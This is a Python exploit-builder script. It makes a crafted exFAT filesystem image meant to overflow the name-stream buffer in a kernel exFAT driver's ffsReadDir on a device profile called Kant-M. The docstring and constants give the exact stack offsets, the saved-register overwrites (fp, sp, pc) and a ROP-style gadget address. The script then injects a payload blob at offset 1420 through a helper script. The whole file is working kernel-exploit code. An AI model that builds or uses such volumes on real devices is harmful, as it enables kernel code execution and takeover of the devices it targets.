#!/usr/bin/env python3
# SPDX-License-Identifier: AGPL-3.0-only
# Kant-M adaptation; see docs/PROVENANCE.md.
"""Build the Kant-M exFAT trigger volume (p1).

The cave blob is injected at name-stream byte offset 1420 (0x58c), which is
where `ip` points at the ffsReadDir epilogue:

    exfat_iterate  (exfat_fs.ko, fp_I, r1 = fp_I-0x36c)
      -> FsReadDir (fp_F = fp_I-0x398)
        -> ffsReadDir (fp_S = fp_F-0x20)
             uniname = fp_S-0x230 = fp_I-0x5e8
             ip      = r8+0x310  = fp_I-0x5c
             ip - uniname = 0x58c = 1420

Saved-register slots written directly into the ffsReadDir reload block:

    524 (r5)  = copy_len     copy window 0xc0100904 reads its length from r5
    548 (fp)  = 0xc0008424   copy-window exit frame (CAVE+36; 9-register pop)
    552 (sp)  = 0xc0008e00   scratch stack
    556 (pc)  = 0xc051adec   ldm ip,{r2,r3,r4,r7,r8,sb,sl,sp,lr,pc}

A NUL halfword ends one 30-byte name fragment and the loop continues with the
next fragment.  Kant-M's single zero is the high half of r5=copy_len at stream
offset 526; r6 is supplied by the trampoline, so the untouched tail is harmless.
"""
import argparse
import math
import os
import subprocess
import sys

CAVE = 0xC0008400
FAKE_SP = CAVE + 0xA00
INJECT_OFF = 1420

TARGETS = {
    "kant-m": {
        "ldm_ip": 0xC051ADEC,
        "puts": [
            "548:c0008424",   # fp = copy-window exit frame (9-register pop)
            "552:c0008e00",   # sp = scratch stack
            "556:c051adec",   # pc = ldm ip gadget
        ],
        "r5_copy_len": True,
    },
}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--cave-blob", required=True)
    ap.add_argument("--out", required=True)
    ap.add_argument("--profile", choices=TARGETS, default="kant-m")
    ap.add_argument("--size-mb", type=float, default=8)
    ap.add_argument("--pattern", default="offs16")
    ap.add_argument("--no-probe-file", action="store_true")
    a = ap.parse_args()

    target = TARGETS[a.profile]
    blob_len = os.path.getsize(a.cave_blob)
    num_ext = math.ceil((INJECT_OFF + blob_len) / 30) + 1
    n_entries = num_ext - 1
    if num_ext > 255:
        raise SystemExit(f"num_ext={num_ext} exceeds the u8 field / wraps")
    if 30 * n_entries < INJECT_OFF + blob_len:
        raise SystemExit("computed stream is too short for the injection")

    puts = list(target["puts"])
    if target["r5_copy_len"]:
        puts.insert(0, f"524:{blob_len:08x}")

    here = os.path.dirname(os.path.abspath(__file__))
    mk = os.path.join(here, "mk_trigger.py")
    cmd = [sys.executable, mk, a.out,
           "--size-mb", str(a.size_mb),
           "--num-ext", str(num_ext),
           "--entries", str(n_entries),
           "--pattern", a.pattern]
    for p in puts:
        cmd += ["--put", p]
    cmd += ["--inject-allow-zero", f"{INJECT_OFF}:{a.cave_blob}"]
    if a.no_probe_file:
        cmd.append("--no-probe-file")
    subprocess.run(cmd, check=True)
    print(f"[{a.profile}] num_ext={num_ext} entries={n_entries} "
          f"stream={30*n_entries} bytes blob={blob_len} bytes "
          f"inject={INJECT_OFF} end={INJECT_OFF+blob_len}")


if __name__ == "__main__":
    main()
